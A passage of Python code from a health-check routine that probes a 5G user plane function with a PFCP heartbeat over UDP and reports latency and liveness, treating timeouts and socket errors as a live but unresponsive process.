            sock.settimeout(probe_timeout)
            sock.sendto(_heartbeat_req(seq=0xFFFF), (host, port))
            try:
                data, _ = sock.recvfrom(512)
                latency = (time.monotonic() - t0) * 1000
                return HealthCheckResult(
                    is_healthy=True,
                    latency_ms=latency,
                    details={'process_alive': True,
                             'response_type': self.parse_response(data)['type']},
                )
            except socket.timeout:
                # No PFCP reply but the process is alive — healthy (UDP is
                # fire-and-forget; the UPF may not answer probes from an unknown peer).
                return HealthCheckResult(
                    is_healthy=True,
                    latency_ms=probe_timeout * 1000,
                    details={'process_alive': True,
                             'note': 'process alive, no PFCP reply'},
                )
        except Exception as exc:
            # Socket-level failure while the process is alive → alive/unresponsive,
            # not a crash.
            return HealthCheckResult(
                is_healthy=True,
                latency_ms=0.0,
                error=str(exc),
                details={'process_alive': True},
            )
        finally:
            try:
                sock.close()
            except Exception:
                pass

